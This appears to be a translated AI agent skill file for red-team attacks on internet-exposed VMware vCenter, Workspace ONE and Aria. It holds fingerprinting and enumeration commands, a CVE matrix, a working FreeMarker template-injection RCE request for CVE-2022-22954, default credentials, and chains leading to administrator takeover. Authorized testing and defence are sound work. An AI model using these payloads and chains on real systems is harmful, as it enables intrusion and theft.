---
name: vmware-vcenter-attack
description: VMware vSphere / vCenter Server external attack matrix — version fingerprinting, the high-impact CVE chain (CVE-2021-21972 vRealize unauth file upload, CVE-2021-21985 vSAN plugin RCE, CVE-2022-22954 Workspace ONE SSTI, CVE-2023-20887 Aria RCE, CVE-2024-37085 ESXi AD bypass, CVE-2023-34048 vCenter DCERPC OOB write APT-exploited), default credentials, SSO configuration disclosure, vmdir LDAP enumeration, ESXi Open SLP RCE history. ONLY for vCenter / Workspace ONE / Aria instances exposed to the internet — internal-network vCenter is out of scope per the external-only boundary. Use when recon shows port 443 with vCenter banner, `/ui` redirect, `/websso/SAML2/Metadata`, or VMware product fingerprints.
sources: vmware-security-advisories, public-cve-databases, redteam-knowledge, disclosed-cves, cisa-kev, mandiant-zdi-writeups
report_count: 10
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/vmware-vcenter-attack/SKILL.md](../../../../skills/vmware-vcenter-attack/SKILL.md)

## 何时使用

当外部侦察显示以下任一项时触发：

- 横幅："VMware vCenter Server"、"VMware vSphere Client"
- URL 路径：`/ui`、`/ui/login`、`/websso/SAML2/Metadata`、`/sdk`、`/mob`（Managed Object Browser）
- TLS 证书 SAN 包含 `vcenter` / `vsphere` / `vcsa` / `psc` / `vmware`
- Workspace ONE Access / Identity Manager：`/SAAS`、`/SAAS/auth`、`/SAAS/login`、`/SAAS/horizon`
- VMware Aria / vRealize：`/vco`、`/vco-controlcenter`、`/orchestrator`、`/lcm/api/v1`
- Horizon View：`/portal`、`/admin`

不要用于：

- 内网 vCenter（范围外 —— 外部边界纪律）
- 仅暴露的纯 ESXi hypervisor 而无管理平面（罕见出现在互联网；标记为单独发现项）

---

## 步骤 1 —— 版本指纹识别

```bash
TARGET="vcenter.target.com"

# Build info endpoint (often public; revealing exact patch level)
curl -sk "https://$TARGET/sdk/vimServiceVersions.xml"

# UI build (visible in page source)
curl -sk "https://$TARGET/ui/login" | grep -oE 'build[^"]{0,40}'
curl -sk "https://$TARGET/ui/" | grep -oE 'vsphere[^"]{0,40}'

# REST API version (vSphere 7+)
curl -sk "https://$TARGET/api/appliance/system/version"

# Cert metadata
echo | openssl s_client -connect "$TARGET:443" -servername "$TARGET" 2>/dev/null | openssl x509 -noout -text | grep -A1 "Subject Alt"

# SSO Admin Service (info disclosure)
curl -sk "https://$TARGET/sso-adminserver/sdk/vsphere.local"
curl -sk "https://$TARGET/websso/SAML2/Metadata/vsphere.local"
```

通过 VMware 公告（vmware.com/security/advisories）将 build → 版本 → CVE 适用性映射起来。

---

## 步骤 2 —— CVE 矩阵（可外部利用，按历史影响排序）

| CVE                      | 受影响                                     | 向量                                                                           | 状态                                              |
| ------------------------ | ------------------------------------------ | ------------------------------------------------------------------------------ | ------------------------------------------------- |
| **CVE-2024-37085**       | ESXi 7.0/8.0 < 特定补丁                    | AD 组 "ESX Admins" 自动管理员绕过                                              | High —— 域接管→ESXi RCE，已在勒索软件行动中被利用 |
| **CVE-2024-22273**       | ESXi/Workstation/Fusion/vCenter 存储控制器 | OOB 读/写 —— 需要 VM 本地访问（不是预认证网络 SSRF；见第 9 节）                | Important（CVSS 8.1），非外部预认证               |
| **CVE-2024-22252/53**    | Workstation/Fusion（非 vCenter）           | 沙箱逃逸                                                                       | 非外部                                            |
| **CVE-2023-34048**       | vCenter 7/8 < 特定 build                   | DCE/RPC 预认证堆 OOB 写 → RCE                                                  | Critical，2023-10 修复                            |
| **CVE-2023-20887**       | Aria Operations for Networks               | 预认证命令注入 → RCE                                                           | Critical                                          |
| **CVE-2023-20892**       | vCenter 7/8                                | DCE/RPC 中的 use-after-free                                                    | High                                              |
| **CVE-2022-31656/31659** | Workspace ONE Access 21.x                  | 预认证 SSRF + 认证绕过                                                         | Critical 串联                                     |
| **CVE-2022-22954**       | Workspace ONE Access                       | 预认证服务端模板注入（SSTI）→ RCE                                              | Critical，被广泛利用                              |
| **CVE-2021-22005**       | vCenter 6.7/7.0 < build                    | Analytics 服务预认证文件上传 → RCE                                             | Critical                                          |
| **CVE-2021-21985**       | vCenter 6.5/6.7/7.0 < build                | vSAN Health Check 插件预认证 RCE                                               | Critical                                          |
| **CVE-2021-21972**       | vCenter 6.5/6.7/7.0 < build                | vRealize 插件 `/ui/vropspluginui/rest/services/uploadova` 预认证文件上传 → RCE | Critical，被大量利用                              |
| **CVE-2020-3992**        | ESXi OpenSLP                               | 预认证 use-after-free → RCE                                                    | Critical，ESXi 勒索软件向量                       |
| **CVE-2019-5544**        | ESXi OpenSLP                               | 预认证堆溢出                                                                   | Critical                                          |

---

## 步骤 3 —— CVE-2021-21972 探测（在陈旧设备上仍常见）

```bash
# Detection only — DO NOT execute the file upload without explicit scope OK
curl -sk -o /dev/null -w "%{http_code}\n" \
  "https://$TARGET/ui/vropspluginui/rest/services/uploadova"
# 405 → endpoint exists, version vulnerable
# 404 → patched (endpoint removed)
# 401 → patched (auth required)

curl -sk -o /dev/null -w "%{http_code}\n" \
  "https://$TARGET/ui/vropspluginui/rest/services/getstatus"
```

Mikhail Klyuchnikov 的公开 PoC 已存在；未经明确的 RCE 尝试授权，不要对客户基础设施执行。

---

## 步骤 4 —— CVE-2022-22954（Workspace ONE SSTI）探测

```bash
# Stage A — detection only: reachability + baseline. No command execution yet.
curl -sk -o /tmp/wone_baseline.txt -w "%{http_code}\n" \
  "https://$TARGET/catalog-portal/ui/oauth/verify?error=&deviceUdid=probe"
# 4xx with FreeMarker/catalog-portal error template → endpoint present, candidate vulnerable.
# 404 → patched/removed. Keep the baseline body to diff against Stage B.

# Stage B — execution (ONLY with explicit RCE-attempt sign-off): emit a unique canary
# so a coincidental WAF/error page containing "uid=" cannot be mistaken for real output.
CANARY="VCTR$(head -c8 /dev/urandom | od -An -tx1 | tr -d ' \n')"
curl -sk "https://$TARGET/catalog-portal/ui/oauth/verify?error=&deviceUdid=\${\"freemarker.template.utility.Execution\"?new()(\"echo ${CANARY}; id\")}"
# Confirmed RCE ONLY if the response contains the exact $CANARY echoed back AND "uid=" output
# that is absent from /tmp/wone_baseline.txt (in-band command output, body-diff against baseline).
```

确认 RCE 要求唯一的 `$CANARY` 带内回显加上 Stage-A 基线中不存在的 `uid=` 输出 → critical。停止并报告。仅出现 `uid=` 而无 canary 回显**不是**确认。

---

## 步骤 5 —— 默认凭据（在实验/预发 vCenter 上仍常有效）

| 产品                                 | 默认用户                      | 默认密码                   |
| ------------------------------------ | ----------------------------- | -------------------------- |
| vCenter 6.x                          | `administrator@vsphere.local` | `<set-during-install>`     |
| vCenter Appliance root               | `root`                        | `vmware`（遗留）或 `<set>` |
| ESXi root                            | `root`                        | `<blank>` 或 `vmware`      |
| vCenter Server Appliance Mgmt (5480) | `root`                        | `<set-during-install>`     |
| Aria Operations                      | `admin`                       | `vmware`（遗留）           |
| Workspace ONE                        | `admin`                       | `<set>`                    |

⚠ **不要喷洒 vCenter —— `administrator@vsphere.local` 的锁定阈值极低**（通常 3 次尝试 → 60s 锁定，可配置为永久）。仅用高置信度猜测尝试一次。使用从泄露语料库中发现的凭据。

---

## 步骤 6 —— SSO / vmdir LDAP 枚举

```bash
# SSO Admin endpoint (frequently exposes domain info)
curl -sk "https://$TARGET/websso/SAML2/Metadata/vsphere.local" | xmllint --format -

# Extract Identity Source info
curl -sk "https://$TARGET/sso-adminserver/sdk/vsphere.local"

# Try anonymous LDAP bind to vmdir (port 389/636 if exposed)
ldapsearch -x -H "ldap://$TARGET:389" -b "" -s base
ldapsearch -x -H "ldap://$TARGET:389" -b "cn=Configuration,cn=vmware,cn=cis,dc=vsphere,dc=local"
```

---

## 步骤 7 —— Managed Object Browser（MOB）—— 经常泄露数据

```bash
curl -skI "https://$TARGET/mob"
# 401 → auth required (good for the defender)
# 200 → MOB exposed → can browse VMs, hosts, datastores, sessions without credentials in some misconfigs

# Auth'd MOB lets you walk the entire vSphere tree:
curl -sk -u 'administrator@vsphere.local:<pw>' "https://$TARGET/mob/?moid=ServiceInstance&doPath=content"
```

---

## 步骤 8 —— vSphere REST API 枚举（凭据后）

```bash
# Get session token
curl -sk -X POST -u 'user@vsphere.local:<pw>' "https://$TARGET/api/session"
# Returns: "<session-token>"

# List VMs
curl -sk -H "vmware-api-session-id: <token>" "https://$TARGET/api/vcenter/vm"

# List hosts
curl -sk -H "vmware-api-session-id: <token>" "https://$TARGET/api/vcenter/host"

# List datastores
curl -sk -H "vmware-api-session-id: <token>" "https://$TARGET/api/vcenter/datastore"

# Datastore file download (HUGE — VMDK files, snapshots, credentials in cloud-init)
# /folder/<path>?dsName=<ds>&dcPath=<dc>
curl -sk -H "vmware-api-session-id: <token>" "https://$TARGET/folder?dsName=datastore1&dcPath=Datacenter"
```

---

## 步骤 9 —— Workspace ONE Access 特定路径

```bash
# Metadata
curl -sk "https://$TARGET/SAAS/auth/saml/response"
curl -sk "https://$TARGET/SAAS/auth/wsfed/services/idp"
curl -sk "https://$TARGET/SAAS/jersey/manager/api/health"
curl -sk "https://$TARGET/catalog-portal/services/airwatch/identifiers"

# Login page
curl -sk "https://$TARGET/SAAS/login/0"
```

---

## 步骤 10 —— Aria / vRealize 特定路径

```bash
# vRealize Operations Manager
curl -sk "https://$TARGET/suite-api/api/versions"
curl -sk "https://$TARGET/casa/nodes/thumbprints"

# Aria Automation
curl -sk "https://$TARGET/csp/gateway/am/api/about"
curl -sk "https://$TARGET/cluster-administration/api/health"

# vRealize Orchestrator
curl -sk "https://$TARGET/vco/api/about"
curl -sk "https://$TARGET/vco-controlcenter/api/health"
```

---

## 工具

- **`vCenter-Exploit` 合集**（GitHub 上针对 21972、21985、22005 的多个 PoC）
- **`Greenbone/openvas-scanner` VMware NASL 插件** —— 版本检测
- **`nuclei`** 模板：`vmware-vcenter-*.yaml`、`cve-2021-21972.yaml`、`cve-2022-22954.yaml`
- **`Metasploit`** 模块：`exploit/multi/http/vmware_vcenter_*`

---

## 检测模式（防御方/SOC 会看到什么）

- `/ui/vropspluginui/*` 上过多 404 —— IDS 特征
- 来自非管理 IP 的对 `/sdk` 的 POST
- `administrator@vsphere.local` 认证失败
- TLS 握手指纹变化
- 插件上传到 vRealize 端点

配合 `mid-engagement-ir-detection` 技能 —— vCenter 在成熟 SOC 中受到重度监控。

---

## 仅外部边界检查

若侦察显示 vCenter 仅通过 VPN 可达（非直连互联网）→ 停止。那是内部基础设施，按 `feedback_skill_boundaries` 属于仅外部 AI 范围之外。内部 vCenter 工作由用户直接处理。

互联网暴露的 vCenter 不幸在边界上很常见 —— 且往往过时多年。2021-21972 / 21985 / 22954 三连击在 2026 年仍能带来收益，因为 hypervisor 管理的打补丁周期缓慢且由厂商管理。

---

## 严重性评分指导（红队交付语境）

| 发现项                                    | 严重性                              |
| ----------------------------------------- | ----------------------------------- |
| vCenter 在互联网上，补丁当前              | Informational（攻击面备注）         |
| vCenter 在互联网上，缺少含公开 RCE 的补丁 | **Critical**（整个虚拟化平面失陷）  |
| vCenter 在互联网上 + 默认管理员密码       | **Critical**（立即完全接管）        |
| Workspace ONE 在互联网上，未修补 22954    | **Critical**                        |
| MOB 可匿名访问                            | **High**（完整拓扑泄露）            |
| /sdk 可达 + 仅版本泄露                  | **Medium**（信息泄露 + 攻击面集中） |

---

## 反模式

- **不要喷洒 vCenter SSO** —— 锁定很激进；常只有一次机会
- **未经明确授权不要执行文件上传 PoC** —— 它们会创建持久 webshell；清理开销与审计痕迹
- **不要把互联网上的 ESXi 管理面与 vCenter 混淆** —— 不同攻击面；ESXi Open SLP CVE 针对端口 427
- **不要跳过 SSL 握手横幅检查** —— VMware 在此暴露版本；这是噪声最低的初始探测

---

## 通往相邻技能的桥梁

- `enterprise-vpn-attack` —— vCenter 常是 VPN 后的目标；若 VPN 被攻破，vCenter 是自然的下一支点（但属内部 —— 交由用户处理）
- `m365-entra-attack` —— vCenter SSO 有时联合到 Entra；凭据链桥接
- `mid-engagement-ir-detection` —— vCenter 监控很敏感；预期评估中途出现缓解
- `redteam-report-template` —— vCenter 发现项需要清晰的爆炸半径框架（这是虚拟化平面，而不只是一个应用）

---

## 相关技能与利用链

- **`hunt-saml`** —— vCenter Workspace ONE / VMware Identity Manager 在 `/SAAS/API/1.0/GET/metadata/idp.xml` 发布 SAML SP 元数据，并在可预测的 ACS URL 消费断言。利用链原语：vCenter SAML SP 元数据可达 → IdP 指纹识别 → `hunt-saml` 对联合 IdP 执行 XSW1-XSW8 → 伪造断言且 `userPrincipalName=administrator@vsphere.local` → SP 冒充为 vCenter 管理员 → 完整虚拟化平面接管。
- **`hunt-rce`** —— VMware 的高影响 CVE 目录（CVE-2021-21972、CVE-2021-21985、CVE-2022-22954、CVE-2023-20887）几乎全是预认证 RCE。利用链原语：通过 SSL 横幅或 `/ui/login` 响应体进行 vCenter 版本指纹识别 → 确认补丁级别缺失 → 使用匹配 CVE PoC 的 `hunt-rce` 反序列化/SSTI gadget → vCenter 设备上的 `root` → 铸造 API token → 集群范围 VM 控制。
- **`enterprise-vpn-attack`** —— VPN 失陷 + 仅内部的 vCenter 是自然的 VPN 后支点，但仅外部评估范围有时禁止。利用链原语：VPN 设备 CVE → 企业网络内立足点 → 若范围允许，`vmware-vcenter-attack` 可在仅内部 vCenter 上开展 → 数据中心接管。
- **`m365-entra-attack`** —— 某些 VMware 部署将 vCenter SSO 联合到 Entra。利用链原语：vCenter SSO 发现 → AuthURL 指向 `login.microsoftonline.com` → `m365-entra-attack` 对 `administrator@vsphere.local` 同步身份执行 Entra ATO → SAML 断言 → vCenter 管理员，而无需暴力破解 vCenter SSO。
- **`mid-engagement-ir-detection`** —— VMware vSAN/vCenter 告警很敏感；预期 SOC 在检测后数小时内修补或阻断。利用链原语：确认的 vCenter CVE → 在尝试利用之前运行 `mid-engagement-ir-detection` 基线捕获 → 若响应模式在测试中途变化，将 SOC 修补后的状态捕获为第二个发现项（观察到防御行动）。通过 `redteam-report-template` 打包两者。

---

## 已披露 CVE 与协调披露引用

这些是上述矩阵中每个 CVE 的支撑性公开参考。每个条目都包含厂商公告、原始研究人员文章或 KEV 目录条目，以及（在公开情况下）野外利用参考。

### 1. CVE-2021-21972 —— vCenter `vropspluginui` 未认证任意文件上传（经典预认证 RCE）

- **受影响：** vCenter Server 6.5 < 6.5 U3n、6.7 < 6.7 U3l、7.0 < 7.0 U1c（vRealize Operations vCenter 插件随每个默认安装捆绑 —— Linux 或 Windows 变体对 payload 有影响）。VMware Cloud Foundation 3.x/4.x 也捆绑。
- **攻击流程：** 未认证 POST 到 `/ui/vropspluginui/rest/services/uploadova`，携带含路径遍历条目的 tar/OVA。在 Windows 上以 SYSTEM 身份在 vsphere-ui webroot 下写入 `webshell.jsp`；在 Linux 上将 `authorized_keys` 放到 `/home/vsphere-ui/.ssh/` 下并 SSH 登录。
- **根因：** vRealize Operations 插件暴露的端点缺少任何认证过滤；`uploadova` 处理器未清洗归档条目路径。
- **披露：** 由 Mikhail Klyuchnikov（Positive Technologies / PT SWARM）于 2020 年秋报告；公告 + 补丁于 2021-02-23 以 VMSA-2021-0002 发布；次日 GitHub 上的 PoC 引发大规模扫描。**CISA KEV：** 2021-11-03 加入。2020 年发现，2021 年修复。
- **参考：** https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/23599 ; https://swarm.ptsecurity.com/unauth-rce-vmware/ ; https://www.tenable.com/blog/cve-2021-21972-vmware-vcenter-server-remote-code-execution-vulnerability ; https://attackerkb.com/topics/lrfxAJ9nhV/vmware-vsphere-client-unauth-remote-code-execution-vulnerability-cve-2021-21972

### 2. CVE-2021-21985 —— vCenter vSAN Health Check 插件预认证 RCE

- **受影响：** vCenter Server 6.5 < 6.5 U3p、6.7 < 6.7 U3n、7.0 < 7.0 U2b（vSAN Health Check 插件默认启用，无论是否使用 vSAN）。
- **攻击流程：** 未认证滥用 vSAN Health 插件中的 `ProxygenController` → Java 不安全反射与 SSRF 原语串联 → 以 `vsphere-ui` 身份任意方法调用 → 命令执行。
- **根因：** 缺失输入校验 + 从未认证 REST 面可达的危险反射汇点。
- **披露：** 由 360 Noah Lab 的 Ricter Z（Yang Hao）报告；公告 VMSA-2021-0010 于 2021-05-25 发布。公开 PoC 和 Metasploit 模块数日内跟进；蜜罐观察到活跃利用。2021 年发现，2021 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2021-0010.html ; https://noahblog.360.cn/vcenter-server-rce/ ; https://www.rapid7.com/db/modules/exploit/linux/http/vmware_vcenter_vsan_health_rce/ ; https://www.bleepingcomputer.com/news/security/vmware-warns-of-critical-bug-affecting-all-vcenter-server-installs/

### 3. CVE-2021-22005 —— vCenter Analytics 服务任意文件上传 → RCE

- **受影响：** vCenter Server 6.7 < 6.7 U3o、7.0 < 7.0 U2d。Cloud Foundation 3.x/4.x 捆绑的 vCenter。
- **攻击流程：** 未认证 POST 到端口 443 上的 Analytics 端点（`/analytics/telemetry/ph/api/hyper/send`）将攻击者控制的文件写到预期目录之外；与后续服务滥用串联，以 vCenter 服务账户身份达到 RCE。
- **根因：** Analytics/CEIP 端点未认证文件上传，且未校验目标路径。
- **披露：** VMware 公告 VMSA-2021-0020 于 2021-09-21 发布。@testanull / @wvu 的可用 PoC 在约 72h 内发布；CISA 于 2021-09-24 发布紧急警报。**CISA KEV：** 2021-11-03 加入。2021 年发现，2021 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2021-0020.html ; https://www.cisa.gov/news-events/alerts/2021/09/24/vmware-vcenter-server-vulnerability-cve-2021-22005-under-active-exploit ; https://www.rapid7.com/blog/post/2021/09/21/critical-vcenter-server-file-upload-vulnerability-cve-2021-22005/ ; https://www.bleepingcomputer.com/news/security/working-exploit-released-for-vmware-vcenter-cve-2021-22005-bug/

### 4. CVE-2022-22954 —— Workspace ONE Access / Identity Manager FreeMarker SSTI → RCE

- **受影响：** Workspace ONE Access 21.08.0.1、21.08.0.0、20.10.0.1、20.10.0.0；Identity Manager 3.3.3 → 3.3.6；vRealize Automation 7.6。
- **攻击流程：** 未认证 GET 到 `/catalog-portal/ui/oauth/verify?deviceUdid=${...}` 注入 FreeMarker 模板；`freemarker.template.utility.Execute` 以 `horizon` 服务账户运行 OS 命令。单请求 RCE。
- **根因：** Catalog-portal 端点将攻击者控制的查询参数传入 FreeMarker 渲染，未沙箱化 Execute 工具。
- **披露：** 由 Source Incite 的 Steven Seeley（mr_me）报告；VMware 公告 VMSA-2022-0011 于 2022-04-06 发布。PoC 在 48h 内公开；随后发生广泛的大规模利用。**CISA KEV：** 2022-04-14 加入。CISA AA22-138B（2022 年 5 月）记录了通过此 CVE 遭利用的“大型组织”IR 评估。2022 年发现，2022 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2022-0011.html ; https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-138b ; https://srcincite.io/blog/2022/04/19/cve-2022-22954-vmware-workspace-one-access-pre-auth-rce.html ; https://www.crowdsec.net/blog/new-surge-in-vmware-cve-2022-22954-exploit-attempts

### 5. CVE-2022-22972 —— Workspace ONE Access / Identity Manager / vRealize Automation Host 头认证绕过

- **受影响：** Workspace ONE Access 21.08.0.1；Identity Manager 3.3.3–3.3.6；vRealize Automation 7.6（以及下游 Cloud Foundation 捆绑包）。
- **攻击流程：** 在本地域登录流程中操纵 HTTP `Host` 头；服务器将其内部校验请求路由到攻击者控制的主机名 → 返回管理员会话而无合法凭据。
- **根因：** Host 头未经校验即用作内部认证校验请求的目标 —— 经典的 SSRF 打向自身并提升信任。
- **披露：** 由 Innotec Security 的 Bruno López 报告；VMware 公告 VMSA-2022-0014 于 2022-05-18 发布。**CISA Emergency Directive 22-03**（2022-05-18）命令所有美国联邦民用机构在 2022-05-24 前修补或移除受影响的 VMware 安装 —— 这些机构六周前刚因 CVE-2022-22954 被要求做同样的事。2022 年发现，2022 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2022-0014.html ; https://www.cisa.gov/news-events/directives/ed-22-03-mitigate-vmware-vulnerabilities ; https://www.rapid7.com/blog/post/2022/05/19/cve-2022-22972-critical-authentication-bypass-in-vmware-workspace-one-access-identity-manager-and-vrealize-automation/ ; https://www.assetnote.io/resources/research/understanding-cve-2022-22972-vmware-workspace-one-access-auth-bypass

### 6. CVE-2023-20887 —— VMware Aria Operations for Networks（vRealize Network Insight）预认证命令注入 → RCE

- **受影响：** Aria Operations for Networks（原 vRealize Network Insight / vRNI）6.2 到 6.10。
- **攻击流程：** 双问题链 —— (a) 到达管理接口上暴露的 Apache Thrift 端点而无需认证，(b) 将 shell 元字符注入传给 `bash -c` 调用的参数。单次未认证 POST → root。
- **根因：** Thrift RPC 端点无认证暴露 + 下游将用户输入拼入 shell 字符串。
- **披露：** 由 Summoning Team 的 Sina Kheirkhah（@SinSinology）报告给 ZDI；公告 VMSA-2023-0012 于 2023-06-07 发布。公开 PoC 同周发布。**CISA KEV：** 在观察到野外利用后于 2023-06-22 加入。2023 年发现，2023 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2023-0012.html ; https://summoning.team/blog/vmware-vrealize-network-insight-rce-cve-2023-20887/ ; https://blogs.juniper.net/en-us/threat-research/cve-2023-20887-vmware-aria-operations-for-networks-unauthenticated-remote-code-execution ; https://github.com/sinsinology/CVE-2023-20887

### 7. CVE-2023-34048 —— vCenter Server DCERPC 预认证越界写 → RCE（APT 利用的零日）

- **受影响：** vCenter Server 7.0 < 7.0 U3o、8.0 < 8.0 U1d/U2b；VMware Cloud Foundation 捆绑包。
- **攻击流程：** 未认证网络行为者向 vmdir/vmafd 服务发送构造的 DCE/RPC 包 → DCE/RPC 协议实现中的越界写 → 内存损坏 → 代码执行。取证线索：`vmdird` 在部署后门前不久崩溃。
- **根因：** vCenter 管理服务 DCE/RPC 编组层中的 OOB 写。
- **披露：** 由 Trend Micro ZDI 的 Grigory Dorodnov 报告（发布编号 ZDI-23-1623，暗示付费 ZDI 提交 —— 赏金未披露）。公告 VMSA-2023-23 于 2023-10-24 发布。**Mandiant** 后来将野外利用归因于 **UNC3886**（中国关联间谍活动）自 2021 年末起 —— 补丁前约 1.5 年的零日窗口。**CISA KEV：** 2024-01-22 加入。2023 年发现（补丁），自 2021 年起被利用。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2023-0023.html ; https://www.zerodayinitiative.com/advisories/ZDI-23-1623/ ; https://cloud.google.com/blog/topics/threat-intelligence/chinese-vmware-exploitation-since-2021/ ; https://www.bleepingcomputer.com/news/security/chinese-hackers-exploit-vmware-bug-as-zero-day-for-two-years/

### 8. CVE-2024-37085 —— ESXi Active Directory 集成 "ESX Admins" 认证绕过（勒索软件最爱）

- **受影响：** ESXi 7.0 < ESXi70U3q-24585291、ESXi 8.0 < ESXi80U3-24022510；vCenter 管理的集群中 ESXi 已加入 AD。
- **攻击流程：** 拥有足够 AD 权限的攻击者创建（或在删除后重建）一个字面名为 `ESX Admins` 的组并添加账户。ESXi 自动授予每个成员完整管理员权限，而不检查该组在加入时是否存在。端到端：AD 立足点 → 创建组 → 每台域加入的 ESXi 主机上 SSH/API root → 大规模 VM 加密。
- **根因：** 硬编码信任组名 `ESX Admins`，无域范围身份校验。
- **披露：** 由 Microsoft Threat Intelligence 报告；公告 VMSA-2024-0013 于 2024-06-25 发布。**Microsoft Security Blog** 记录了 **Storm-0506 (Black Basta)、Storm-1175、Octo Tempest 和 Manatee Tempest** 勒索软件操作者在补丁前的利用 —— 包括在一家北美工程公司确认的 Black Basta 部署。**CISA KEV：** 2024-07-30 加入。2024 年发现（作为 0-day 被利用），2024 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2024-0013.html ; https://www.microsoft.com/en-us/security/blog/2024/07/29/ransomware-operators-exploit-esxi-hypervisor-vulnerability-for-mass-encryption/ ; https://www.rapid7.com/blog/post/2024/07/30/vmware-esxi-cve-2024-37085-targeted-in-ransomware-campaigns/ ; https://thehackernews.com/2024/07/vmware-esxi-flaw-exploited-by.html

### 9. CVE-2024-22273 —— ESXi / Workstation / Fusion / vCenter 存储控制器 OOB 读/写

- **关于原始工单的说明：** 该 CVE 在简报中被列为“Aria SSRF”，但实际 NVD 记录描述的是 **ESXi/vCenter 存储控制器越界读/写**，而非 Aria SSRF。2024 周期中最接近 Aria SSRF 的相邻问题是 **CVE-2023-34063**（VMSA-2024-0001）—— Aria Automation 缺失访问控制，允许已认证跨组织访问；CVSSv3 9.9。两者均被引用，以保证矩阵在技术上准确。
- **受影响（CVE-2024-22273）：** ESXi 7.0/8.0、Workstation 17.x、Fusion 13.x。vCenter Server 打包变体。需要启用存储控制器的 VM 本地访问。
- **攻击流程：** 启用存储控制器的 VM 可发出构造的 I/O 以在主机上触发 OOB 读/写 → 信息泄露或主机 DoS（逃逸未直接证明）。CVSS 8.1（Important）。
- **根因：** 存储控制器模拟路径中缺失边界检查。
- **披露：** 由 TianGong Team, Legendsec @ Qi'anxin Group 的 Hao Zheng（@zhz）和 Jiaqing Huang（@s0duku）报告。公告 VMSA-2024-0011 于 2024-05-21 发布。2024 年发现，2024 年修复。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2024-0011.html ; https://nvd.nist.gov/vuln/detail/CVE-2024-22273 ; https://www.rapid7.com/db/vulnerabilities/vmsa-2024-0011-cve-2024-22273/
- **Aria 专属伴随项 —— CVE-2023-34063（VMSA-2024-0001）：** Aria Automation 8.11.x–8.14.x 缺失访问控制 —— 已认证行为者获取对远程工作流的未授权跨组织访问。CVSSv3 9.9。在 Aria Automation 8.16 中修复。参考：https://www.vmware.com/security/advisories/VMSA-2024-0001.html ; https://www.cisa.gov/news-events/alerts/2024/01/17/vmware-releases-security-advisory-aria-automation

### 10. CVE-2020-3992 + CVE-2021-21974 —— ESXi OpenSLP 预认证 use-after-free / 堆溢出（ESXiArgs 勒索软件向量）

- **受影响：** ESXi 6.5、6.7、7.0 在 OpenSLP 补丁之前（ESXi70U1c-17325551 / ESXi670-202102401-SG / ESXi650-202102101-SG）。TCP/427 上的 OpenSLP 服务。
- **攻击流程：** 未认证攻击者向端口 427 发送构造的 SLP 包 → SLP 守护进程内存损坏 → 在 hypervisor 上以 root 执行代码。CVE-2020-3992 是 use-after-free（VMSA-2020-0023）；CVE-2021-21974 是堆溢出变体（VMSA-2021-0002，与 21972 同一发布波次）。
- **根因：** OpenSLP 守护进程 —— 长期弃用，直到 2021 年仍默认暴露 —— 对 SLP 消息帧的解析不安全。
- **披露：** CVE-2020-3992 由 Trend Micro ZDI 的 Lucas Leong 报告（ZDI-20-1376，付费 ZDI 提交）。CVE-2021-21974 同样由 Trend Micro ZDI 的 Lucas Leong 报告。**CISA KEV：** CVE-2020-3992 于 2021-11-03 加入；CVE-2021-21974 于 2023-02-08 加入。**ESXiArgs 勒索软件行动**（2023 年 2 月）通过 CVE-2021-21974 击中约 3,800 台互联网暴露主机 —— 补丁可用两年后。VMware 在后续版本中默认禁用 SLP。2020/2021 年发现，2020/2021 年修复，2023 年大规模利用。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2020-0023.html ; https://www.vmware.com/security/advisories/VMSA-2021-0002.html ; https://www.zerodayinitiative.com/advisories/ZDI-20-1376/ ; https://www.cisa.gov/known-exploited-vulnerabilities-catalog ; https://www.bleepingcomputer.com/news/security/massive-esxiargs-ransomware-attack-targets-vmware-esxi-servers-worldwide/ ; https://www.recordedfuture.com/blog/esxiargs-ransomware-targets-vmware-esxi-openslp-servers

### 额外：CVE-2022-31656 —— Workspace ONE Access / Identity Manager / vRealize Automation 认证绕过（22972 后续跟进）

- **受影响：** 与 22954/22972 相同的产品矩阵。Workspace ONE Access 21.08.x；Identity Manager 3.3.3–3.3.6；vRealize Automation 7.6。
- **攻击流程：** 仅网络行为者在未认证的情况下获得管理员权限；与 CVE-2022-31659（已认证 RCE）串联后，该组合产生预认证管理员 RCE —— 22954+22972 组合的精神继承者。
- **根因：** 本地域认证流程信任一个可在无先前认证时提供的参数。
- **披露：** 由 VNG Security 的 **PetrusViet** 报告；公告 VMSA-2022-0021 于 2022-08-02 发布。PetrusViet 发布了利用链文章 + PoC。2022 年。
- **参考：** https://www.vmware.com/security/advisories/VMSA-2022-0021.html ; https://www.greynoise.io/blog/vmware-workspace-one-vulnerabilities-cve-2022-31656-and-cve-2022-31659 ; https://attackerkb.com/topics/RuMGC8Q1pE/cve-2022-31656

---

## 关键元参考（跨 CVE）

- **CISA KEV 目录（VMware 过滤）：** https://www.cisa.gov/known-exploited-vulnerabilities-catalog?search_api_fulltext=vmware —— VMware 是代表性最强的厂商之一；在评定严重性前在此交叉核对任何 vCenter/ESXi/Workspace 发现项。
- **Broadcom（原 VMware）公告索引：** https://support.broadcom.com/security-advisories （旧版 https://www.vmware.com/security/advisories.html ）。按 VMSA-YYYY-NNNN 搜索。
- **ZDI 已发布公告：** https://www.zerodayinitiative.com/advisories/published/ —— 筛选 "VMware" 以获取经典付费赏金披露（CVE-2020-3992、CVE-2023-34048、多个 Aria Operations 和 vRNI）。
- **Mandiant UNC3886 报告：** Google Cloud Threat Intelligence 拥有关于长尾 vCenter 零日利用的最深入已发布取证轨迹。在 vCenter 可达的目标上工作时，配合 `mid-engagement-ir-detection` 技能。

上述每个条目的共同模式：**VMware 管理平面 CVE 都是预认证的、网络可达的，并在补丁发布数日内被大规模利用。** 当外部侦察发现这些产品处于落后一个补丁的级别时，那是一个 Critical 发现项，值得在交付物中当天点出 —— 而不是 Medium 信息泄露。
